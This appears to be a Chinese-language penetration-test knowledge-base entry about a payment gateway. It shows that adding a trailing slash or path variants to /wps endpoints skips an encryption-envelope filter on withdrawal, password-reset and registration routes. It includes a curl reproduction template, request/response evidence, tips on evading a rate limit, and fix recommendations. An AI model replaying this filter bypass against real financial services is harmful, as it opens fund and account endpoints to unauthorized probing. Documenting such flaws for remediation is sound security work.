# TCG /wps 网关：路径尾斜杠摘除 encryption.required 加密信封门

## 一、一句话结论

同一请求，唯一变量是路径末尾多一个 `/`，`encryption.required` 硬门（RSA/DES 信封过滤器）就不再执行。
响应从 `400 / 116B / x-error-code: encryption.required`（`x-module-id` 有值）翻转为
`401 / 187B login.not.session` 或 `400 / 165B function.not.available`（`x-module-id` 为空）。
效果：暴露面从「信封 + 会话」双门降为「仅会话」单门，四条资金/身份写接口的真实路由与参数校验面被打开。

> 与 `kb#778` 的关系：778 聚焦 `/wps/v2/transaction/withdraw/` 单点的 DTO 字段/类型预言机；
> 本条是**同一缺陷的四端点泛化 + 判据口径勘误**（真正判据是 encryption.required 消失，不是 x-module-id 变空），
> 并给出阴性/反向/2×2 三组对照。两条可配合使用，不要重复手搓。

## 二、前置条件

1. **零凭据**：不需要账号、不需要 `Authorization`、不需要构造 RSA/DES 信封。
2. 必带租户头 `Merchant: <merchant>`（白标租户码，可从 `/wps/system/whitelabel` 匿名取得，或前端 JS 硬编码）与 `Language: en`。
3. 必须 `curl --path-as-is`：否则客户端会把尾斜杠归一化，回落到 canonical 形态 → 假阴性（误判"没有这个面"）。
4. 必须 `--noproxy '*'` 直连：走本机/平台代理会得到假阴性或 TLS EOF。
5. 单线程 ≥1 req/s：高频会触发 `403 / 170B login.ip.restricted` 风控。

## 三、命令模板

```bash
export T='https://<target>'
export MER='<merchant>'
req(){ curl -sS --path-as-is --noproxy '*' -D- -o- -X "$1" "$T$2" \
  -H "Merchant: $MER" -H 'Language: en' -H 'Content-Type: application/json' \
  --data-binary '{}' ; }
```

## 四、基线 → 阳性（唯一变量 = 尾斜杠）

| 端点 | canonical（基线） | 尾斜杠（阳性） |
|---|---|---|
| `POST /wps/v2/transaction/withdraw` | `400 / 116B` `encryption.required` `x-module-id: WTHDRW3` | `401 / 187B` `login.not.session` `x-module-id: 空` |
| `POST /wps/v2/member/paymentPassword/reset2` | `400 / 116B` `encryption.required` `x-module-id: RESPAYPASS3` | `401 / 187B` `login.not.session` `x-module-id: 空` |
| `POST /wps/member/password/bindAndReset` | `400 / 116B` `encryption.required` `x-module-id: CHNGPASSMAIL3, CHNGPASSVERIF3` | `400 / 165B` `function.not.available` `x-module-id: 空` |
| `PUT /wps/member/register` | `400 / 116B` `encryption.required` `x-module-id: REG3` | `400 / 165B` `function.not.available` `x-module-id: 空` |

基线响应体样例：
```json
{"success":false,"errorCode":"encryption.required","message":"Login Failed, Please Try To Login Again (#652-69kj3)"}
```
阳性响应体样例：
```json
{"success":false,"errorCode":"login.not.session","message":"You are not signed in, or you may have been logged out due to a login from another device. Please sign in again. (#385-y2tva)"}
```
每条端点 3/3 轮稳定复现。

## 五、阴性对照（排除通配路由 / WAF 伪造）

```
POST /wps/v2/qq9z7x   → 500 / 117B x-error-code: rest_not_found  x-module-id: 空
POST /wps/v2/qq9z7x/  → 500 / 117B x-error-code: rest_not_found  x-module-id: 空
```
随机路径在有无尾斜杠下**逐字节同体**，与真实端点的 `116→187` / `116→165` 跃迁完全不同
⇒ 跃迁来自真实路由差异，不是兜底路由或 WAF 随机改写。

## 六、反向对照（关键判据勘误）

```
GET /wps/system/status        → 200 / 42102B  x-module-id: COMM3   （该端点本就免鉴权、免信封）
GET /wps/system/status/       → 400 / 165B   function.not.available
```
`x-module-id` 变空在几乎所有端点尾斜杠后都会发生（包括本来就不需要信封的端点），
**所以「x-module-id 空」不是绕过判据**。唯一判据是：**`encryption.required` 消失**，
且必须用「同端点的 canonical 形态确实返回 encryption.required」作为前置基线。

## 七、排除非路径因素（2×2 单变量）

```
POST /wps/session/login  + application/json          → 400 / 103B encryption.required  mod=COMM3
POST /wps/session/login  + x-www-form-urlencoded     → 400 / 103B encryption.required  mod=COMM3
POST /wps/session/login/ + application/json          → 400 / 152B function.not.available
POST /wps/session/login/ + x-www-form-urlencoded     → 500 / 99B  unknown_err
```
四种组合全部离开 `encryption.required` ⇒ 由**路径（路由选择）**决定，不是 Content-Type 决定。

## 八、路径变体横向

- `/`、`//`、`///`、`%2f`、`%2f%2f`、`/./`、`%2e/` 与单尾斜杠同效（均离开 `encryption.required`）。
- `;matrix`（如 `/wps/member/info/;x`）→ `400 / 15B "Invalid request"`：网关显式拒绝，**不是绕过**。
- 中段插入 `/./`（如 `/wps/./member/info`）与 `/lgw/..%2f/wps/...` 前缀改写 → 逐字节等于无斜杠基线（401/187，mod 保留）
  ⇒ 网关未做二次归一化，`..%2f` 不能跨挂载点改写 `/wps`。
- OPTIONS 对照：`/wps/member/register` 与 `/wps/member/register/` 的 `Allow` 均为 `[OPTIONS,PUT]`；
  `/wps/session/login` 与 `login/` 均为 `[OPTIONS,POST]` ⇒ 路由表未分叉，差异纯在过滤器链的路径匹配。

## 九、影响边界（诚实口径，别越界）

1. **会话门没有被摘除**：`GET /wps/member/info`、`/wps/member/info/funds/consolidated`、
   `/wps/v2/wallets/balance` 在全部 9 种路径变体下恒定 `401 / 187B login.not.session`。
   用历史真实会话 token 复测已失效（401），故「仅凭 token 即直达提现」在本轮**未验证**，不构成本条结论。
2. **部分端点尾斜杠后落 #543 路由级泛化拒绝**：`register/`、`bindAndReset/` 返回
   `400 / 165B function.not.available`，业务层未被调用（详见 kb#778 的 13 变体边界闸）。
   拿到有效会话后必须补做边界闸，否则不能宣称可写/可出款。
3. `POST /wps/transaction/upload/depositImage` 的 body 存在性检查先于 session 门：
   无 Content-Type/无 body → `500 / 99B unknown_err`；带真实 multipart part → `401 / 187B`（有无斜杠皆然）。
4. 本条的确定性结论只有一条：**加密信封过滤器可被尾斜杠路径形态完全跳过**（auth-validate control 缺陷），
   若下游仅依赖信封门做防护，则该防护形同不存在。

## 十、失败时的常见原因

1. 没加 `--path-as-is`，客户端归一化尾斜杠 → 回落 canonical 的 `#652 encryption.required`，误判"不存在"。
2. 带了 `Authorization` 头（哪怕垃圾值）→ 分支改变，看不到 401/187 的阳性形态。
3. 缺 `Merchant` 头 → 租户路由失败，落到别的错误档。
4. 走了代理（未 `--noproxy '*'`）→ 假阴性或 TLS EOF。
5. 请求过快 → `403 / 170B login.ip.restricted`，被当成"不通"。
6. 把 `x-module-id` 变空当成绕过判据 → 误报（见第六节反向对照）。

## 十一、修复建议

1. 过滤器统一用 `/**` 或 `pathMatch` 覆盖尾斜杠、双斜杠、`%2f`、`/./`、`%2e/` 等归一化形态，
   不要按精确路径字符串注册 filter mapping。
2. 过滤器默认拒绝：进入 `/wps/**` 后先判定是否需要信封，需要则一律校验，不允许"路由没匹配到就跳过"。
3. 网关做一次统一路径归一化后再路由，并把归一化结果同时喂给过滤器链与路由表。